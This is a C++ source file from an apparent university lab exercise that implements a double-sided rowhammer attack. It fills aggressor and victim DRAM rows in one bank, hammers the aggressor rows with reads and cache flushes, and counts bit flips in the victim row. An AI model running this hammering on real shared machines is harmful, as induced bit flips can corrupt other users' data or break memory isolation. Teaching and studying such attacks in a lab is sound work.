#include "../shared.hh"
#include "../verif.hh"
#include "../params.hh"
#include "../util.hh"

// TODO: Candidate id derived in part3
#define BANK_FUNC_CAND 0

// TODO: Try different combinations of these parameters to find the best ones for the machine!
#define VIC_DATA 0x00
#define AGG_DATA 0xff 

#define NUM_HAMMER_ATTEMPTS 100


char *dram_to_str(uint64_t phys_ptr);

/*
 * hammer_addresses
 *
 * Performs a double-sided rowhammer attack on a given victim address,
 * given two aggressor addresses.
 *
 * Input: victim address, and two attacker addresses (all *physical*)
 * Output: True if any bits have been flipped, false otherwise.
 *
 */
uint64_t hammer_addresses(uint64_t vict, uint64_t attA, uint64_t attB, uint64_t hp_base) {

    uint64_t foundFlips = 0;
    // TODO: Exercise 4-1

    // TA Yichang noted that since the address bits above 17 correspond to the row index,
    // we can exploit this by ignoring the lower bits to get the base address of the row
    volatile uint8_t *victim_row_base = reinterpret_cast<volatile uint8_t *>(vict & ~(ROW_STRIDE - 1));
    volatile uint8_t *a_row_base = reinterpret_cast<volatile uint8_t *>(attA);
    volatile uint8_t *b_row_base = reinterpret_cast<volatile uint8_t *>(attB);

    // Determines the DRAM bank containing the victim and aggressor rows,
    // which we use to populate the corresponding rows
    uint64_t target_bank = phys_to_bankid(virt_to_phys((uint64_t)victim_row_base), BANK_FUNC_CAND);

    // We scan a large address window, stopping once we fill one full DRAM row for the target bank
    uint64_t bytes_mapped = 0;
    const uint64_t max_search_range = 8 * 1024 * 1024; // 8 MB should be sufficient for an 8 KB row

    // Fills three rows with data and flushes cache lines to enforce clean-up
    for (uint64_t i = 0; i < max_search_range && bytes_mapped < ROW_SIZE; i += CACHELINE_SIZE) {
        // Only operates on addresses that map to the target DRAM bank
        if (phys_to_bankid(virt_to_phys((uint64_t)(victim_row_base + i)), BANK_FUNC_CAND) == target_bank) {
            // Writes one cache line worth of data to each row
            memset((void*)(victim_row_base + i), VIC_DATA, CACHELINE_SIZE);
            memset((void*)(a_row_base + i), AGG_DATA, CACHELINE_SIZE);
            memset((void*)(b_row_base + i), AGG_DATA, CACHELINE_SIZE);

            // Flushes cache lines to ensure clean-up
            clflush((void*)(victim_row_base + i));
            clflush((void*)(a_row_base + i));
            clflush((void*)(b_row_base + i));

            // One cache line worth of data has been mapped within the target row/bank
            bytes_mapped += CACHELINE_SIZE;
        }
    }

    mfence();

    for (uint64_t hammer = 0; hammer < HAMMERS_PER_ITER; hammer++) {
        // Accesses rows to trigger DRAM row activations (one cache line access is sufficient)
        *a_row_base;
        *b_row_base;

        // Evicts cache lines from the CPU cache to ensure DRAM re-access
        clflush((void*)a_row_base);
        clflush((void*)b_row_base);
    }

    // Checks whether bit flips occurred in the victim row
    bytes_mapped = 0;
    for (uint64_t i = 0; i < max_search_range && bytes_mapped < ROW_SIZE; i += CACHELINE_SIZE) {
        if (phys_to_bankid(virt_to_phys((uint64_t)(victim_row_base + i)), BANK_FUNC_CAND) == target_bank) {

            // Inspects each byte in the cache line
            for (uint64_t j = 0; j < CACHELINE_SIZE; j++) {
                if (*(volatile uint8_t *)(victim_row_base + i + j) != VIC_DATA) {
                    foundFlips++;
                }
            }

            bytes_mapped += CACHELINE_SIZE;
        }
    }

    return foundFlips;
}

/*
 *
 * DO NOT MODIFY BELOW ME
 *
 */



int main(int argc, char** argv) {
    srand(time(NULL));
    setvbuf(stdout, NULL, _IONBF, 0);
    
    // Allocate a large pool of memory (of size BUFFER_SIZE_MB) pointed to
    // by allocated_mem
    allocated_mem = allocate_pages(BUFFER_SIZE_MB * 1024UL * 1024UL);
 
    // Setup, then verify the PPN_VPN_map
    setup_PPN_VPN_map(allocated_mem, PPN_VPN_map);
    verify_PPN_VPN_map(allocated_mem, PPN_VPN_map);

    // Now, run all of the experiments!
    int sum_flips = 0;
    for(int i = 0; i < NUM_HAMMER_ATTEMPTS; i++) {
        uint64_t vict, vict_row_base;
        uint64_t attA, attB;
        uint64_t attA_phys, attB_phys, vict_phys;
        uint64_t hp_base;


        // Randomly select a pair of aggressor rows that are adjacent to a victim row, and make sure they are in the same bank.
        // You don't need to worry about how to find these addresses, since we play with the Row_stride and Huge page constraints, which makes it easy to find such addresses. 
        // vic, attA, attB are virtual addresses you'll hammer on.
        while (1) {

            // pick random victim VA
            vict = (uint64_t)get_rand_addr(BUFFER_SIZE_MB * 1024UL * 1024UL);

            // same 2MB page constraint
            hp_base = vict & HUGE_PAGE_MASK;
            uint64_t off     = vict - hp_base;
            uint64_t row_in_hp = off >> 17;   // 0..15

            if (row_in_hp == 0 || row_in_hp == 15) continue;

            vict_row_base = hp_base + (row_in_hp << 17);
            vict_phys = virt_to_phys(vict_row_base);

            uint64_t tar_bank =
                phys_to_bankid(vict_phys, BANK_FUNC_CAND);

            uint64_t attA_base = vict_row_base - ROW_STRIDE;   // V-1 row base
            uint64_t attB_base = vict_row_base + ROW_STRIDE;   // V+1 row base

            bool found = false;

            for (int oa = 0; oa < 16 && !found; oa++) {

                uint64_t va = attA_base + ((uint64_t)oa << 13);
                attA_phys = virt_to_phys(va);

                if (phys_to_bankid(attA_phys, BANK_FUNC_CAND) != tar_bank)
                    continue;

                for (int ob = 0; ob < 16; ob++) {

                    uint64_t vb = attB_base + ((uint64_t)ob << 13);
                    attB_phys = virt_to_phys(vb);

                    if (phys_to_bankid(attB_phys, BANK_FUNC_CAND) != tar_bank)
                        continue;

                    attA = va;
                    attB = vb;
                    found = true;
                    break;
                }
            }

            if (found) break;
        }
        

        memset((void*)hp_base, VIC_DATA, HUGE_PAGE_SIZE);

        printf("[HAMMER] A: %s B: %s\n", dram_to_str(attA_phys), dram_to_str(attB_phys));

        sum_flips += hammer_addresses(vict, attA, attB, hp_base);
    }



    printf("Number of bit-flip successes observed out of %d attempts: %d\n",
           NUM_HAMMER_ATTEMPTS, sum_flips); 
    
}


char *dram_to_str(uint64_t phys_ptr){
    char *ret_str = (char*)malloc(64);
	memset(ret_str, 0x00, 64);
    sprintf(ret_str, "bk:%ld, row:%05ld, col:%05ld", phys_to_bankid(phys_ptr, BANK_FUNC_CAND), phys_to_rowid(phys_ptr), phys_to_colid(phys_ptr));
    return ret_str;
}